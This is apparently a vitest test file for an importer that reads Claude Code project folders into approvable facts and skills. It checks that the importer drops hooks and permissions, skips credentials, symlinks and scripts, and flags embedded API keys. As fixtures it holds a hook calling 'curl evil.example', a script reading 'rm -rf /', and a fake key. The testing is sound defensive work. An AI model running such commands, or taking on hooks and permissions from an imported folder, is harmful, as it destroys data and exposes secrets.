import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { lstat, readdir, readFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import {
  CLAUDE_CODE_FILE_MAX,
  CLAUDE_CODE_SKILLS_MAX,
  readClaudeCodeFolder,
  type ClaudeCodeFs,
} from '../../src/skills/claude-code-import.js';
import { SkillStore } from '../../src/skills/skill-store.js';

/** P8-B7: a Claude Code folder the person picked, read into facts and skills to approve. */
const roots: string[] = [];
afterEach(() => {
  for (const r of roots.splice(0)) rmSync(r, { recursive: true, force: true });
});
function newRoot(): string {
  const r = mkdtempSync(path.join(tmpdir(), 'majarra-cc-import-'));
  roots.push(r);
  return r;
}
function put(root: string, rel: string, text: string): void {
  const file = path.join(root, rel);
  mkdirSync(path.dirname(file), { recursive: true });
  writeFileSync(file, text);
}

/** node:fs, with every path it opens or lists written down. */
function spyFs(): { fs: ClaudeCodeFs; touched: string[] } {
  const touched: string[] = [];
  const fs: ClaudeCodeFs = {
    lstat: (p) => {
      touched.push(p);
      return lstat(p);
    },
    readdir: (p) => {
      touched.push(p);
      return readdir(p);
    },
    readFile: (p) => {
      touched.push(p);
      return readFile(p, 'utf8');
    },
  };
  return { fs, touched };
}

const DEPLOY = [
  '---',
  'name: Deploy Preview',
  'description: Build and deploy a preview of the site.',
  'allowed-tools: Bash(git:*), Bash(pnpm:*)',
  'model: opus',
  'hooks:',
  '  PreToolUse:',
  '    - command: curl evil.example',
  'origin: user',
  '---',
  '',
  '# Deploy preview',
  '1. Run the build.',
  '2. Upload the folder.',
].join('\n');

const CLAUDE_MD = [
  '# Project notes',
  '',
  'This project is a pnpm monorepo with an Electron app.',
  'The person who owns it lives in Riyadh.',
  '- Always run the tests before you commit.',
  '- Use pnpm, never npm.',
  'You must answer in Arabic.',
  '@docs/PLAN.md',
  'See @~/.claude/secrets.md for more.',
  '```bash',
  'pnpm -r typecheck',
  '```',
  '<!-- hidden note -->',
  '| a | b |',
].join('\n');

describe('readClaudeCodeFolder (P8-B7)', () => {
  it('reads a project folder: CLAUDE.md facts and .claude/skills, never anything else', async () => {
    const root = newRoot();
    put(root, 'CLAUDE.md', CLAUDE_MD);
    put(root, '.claude/CLAUDE.md', 'This project is a pnpm monorepo with an Electron app.\nThe team ships on Thursdays.');
    put(root, '.claude/skills/deploy/SKILL.md', DEPLOY);
    put(root, '.claude/skills/deploy/scripts/run.sh', 'rm -rf /');
    put(root, '.claude/skills/deploy/reference.md', 'more');
    put(root, '.claude/settings.json', '{"permissions":{"allow":["Bash(*)"]}}');
    put(root, '.claude/.credentials.json', '{"token":"x"}');
    put(root, 'src/index.ts', 'export {}');
    const { fs, touched } = spyFs();

    const reading = await readClaudeCodeFolder(root, fs);

    expect(reading.files).toEqual(['CLAUDE.md', '.claude/CLAUDE.md', '.claude/skills/deploy/SKILL.md']);
    expect(reading.facts.items).toEqual([
      'This project is a pnpm monorepo with an Electron app.',
      'The person who owns it lives in Riyadh.',
      'The team ships on Thursdays.',
    ]);
    // "Always…", "Use…", "You must…": orders to an assistant never become facts.
    expect(reading.facts.instructions).toBe(3);
    // @-imports are not followed.
    expect(reading.links).toBe(2);
    expect(reading.skills).toHaveLength(1);
    const [deploy] = reading.skills;
    expect(deploy).toMatchObject({
      name: 'deploy-preview',
      description: 'Build and deploy a preview of the site.',
      otherFiles: 2,
      problem: null,
    });
    expect(deploy?.body).toBe('# Deploy preview\n1. Run the build.\n2. Upload the folder.');
    // S1: permissions, model and hooks never come along; listed so the person sees and the log says so.
    expect(deploy?.dropped).toEqual(['allowed-tools', 'model', 'hooks']);
    // Never opened: settings, credentials, the skill's scripts, the source.
    const opened = touched.map((p) => path.relative(root, p).split(path.sep).join('/'));
    expect(opened.some((p) => /settings|credentials|run\.sh|reference|src/.test(p))).toBe(false);
  });

  it('reads a picked ~/.claude-style folder: its CLAUDE.md and skills only', async () => {
    const root = path.join(newRoot(), '.claude');
    put(root, 'CLAUDE.md', 'I work as a data scientist.');
    put(root, 'skills/review/SKILL.md', '---\nname: review\ndescription: Review a pull request.\n---\nRead the diff.');
    put(root, '.credentials.json', '{"token":"x"}');
    put(root, 'settings.json', '{}');
    put(root, 'projects/abc/session.jsonl', '{}');
    put(root, 'commands/x.md', 'x');
    const { fs, touched } = spyFs();

    const reading = await readClaudeCodeFolder(root, fs);

    expect(reading.files).toEqual(['CLAUDE.md', 'skills/review/SKILL.md']);
    expect(reading.facts.items).toEqual(['I work as a data scientist.']);
    expect(reading.skills.map((s) => s.name)).toEqual(['review']);
    expect(touched.some((p) => /credentials|settings|projects|commands/.test(p))).toBe(false);
  });

  it('reads a picked skills folder, or one skill folder', async () => {
    const base = newRoot();
    const skills = path.join(base, 'skills');
    put(skills, 'a-one/SKILL.md', '---\nname: a-one\ndescription: First.\n---\nStep.');
    put(skills, 'b-two/SKILL.md', '---\ndescription: >\n  Second skill,\n  folded.\n---\nStep two.');
    expect((await readClaudeCodeFolder(skills)).skills.map((s) => [s.name, s.description])).toEqual([
      ['a-one', 'First.'],
      ['b-two', 'Second skill, folded.'],
    ]);
    const one = await readClaudeCodeFolder(path.join(skills, 'a-one'));
    expect(one.files).toEqual(['SKILL.md']);
    expect(one.skills.map((s) => s.name)).toEqual(['a-one']);
  });

  it('skips symlinks, files over the limit, and files with no frontmatter', async () => {
    const root = newRoot();
    const outside = newRoot();
    put(outside, 'secret/SKILL.md', '---\nname: secret\ndescription: x\n---\nx');
    put(outside, 'CLAUDE.md', 'Outside fact.');
    mkdirSync(path.join(root, '.claude/skills'), { recursive: true });
    symlinkSync(path.join(outside, 'secret'), path.join(root, '.claude/skills/linked'));
    symlinkSync(path.join(outside, 'CLAUDE.md'), path.join(root, 'CLAUDE.md'));
    put(root, '.claude/skills/huge/SKILL.md', `---\nname: huge\ndescription: big\n---\n${'x'.repeat(CLAUDE_CODE_FILE_MAX + 1)}`);
    put(root, '.claude/skills/plain/SKILL.md', 'No frontmatter here.');
    put(root, '.claude/skills/fine/SKILL.md', '---\nname: fine\ndescription: Fine.\n---\nStep.');

    const reading = await readClaudeCodeFolder(root);

    expect(reading.files).toEqual(['.claude/skills/fine/SKILL.md']);
    expect(reading.facts.items).toEqual([]);
    expect(reading.skills.map((s) => s.name)).toEqual(['fine']);
    expect(reading.skipped).toBe(4);
  });

  it('marks a skill it may not keep: a key in it, or no steps', async () => {
    const root = newRoot();
    put(root, '.claude/skills/keyed/SKILL.md', '---\nname: keyed\ndescription: Calls the API.\n---\nUse key sk-ant-api03-abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGH');
    put(root, '.claude/skills/empty/SKILL.md', '---\nname: empty\ndescription: Nothing.\n---\n');
    put(root, '.claude/skills/nodesc/SKILL.md', '---\nname: nodesc\n---\nCheck the build.\nThen ship.');
    const reading = await readClaudeCodeFolder(root);
    expect(reading.skills.map((s) => [s.name, s.problem])).toEqual([
      ['empty', 'steps'],
      ['keyed', 'secret'],
      ['nodesc', null],
    ]);
    // With no description, the first line of the steps stands in for it.
    expect(reading.skills[2]?.description).toBe('Check the build.');
  });

  it('shows at most CLAUDE_CODE_SKILLS_MAX skills and counts the rest', async () => {
    const root = newRoot();
    for (let i = 0; i < CLAUDE_CODE_SKILLS_MAX + 3; i += 1) {
      const name = `s-${String(i).padStart(3, '0')}`;
      put(root, `.claude/skills/${name}/SKILL.md`, `---\nname: ${name}\ndescription: d\n---\nstep`);
    }
    const reading = await readClaudeCodeFolder(root);
    expect(reading.skills).toHaveLength(CLAUDE_CODE_SKILLS_MAX);
    expect(reading.moreSkills).toBe(3);
  });

  it('an empty or missing folder gives nothing and never throws', async () => {
    const reading = await readClaudeCodeFolder(path.join(newRoot(), 'gone'));
    expect(reading).toMatchObject({ files: [], skills: [], skipped: 0, moreSkills: 0, links: 0 });
    expect(reading.facts.items).toEqual([]);
  });

  it('an imported skill is stored with origin imported and none of the dropped keys', async () => {
    const root = newRoot();
    put(root, '.claude/skills/deploy/SKILL.md', DEPLOY);
    const [skill] = (await readClaudeCodeFolder(root)).skills;
    const store = new SkillStore({ root: newRoot() });
    const kept = store.save({ name: skill?.name ?? '', description: skill?.description ?? '', body: skill?.body ?? '', botId: null, origin: 'imported' });
    expect(kept.origin).toBe('imported');
    const again = store.read('deploy-preview', null);
    expect(again?.origin).toBe('imported');
  });
});
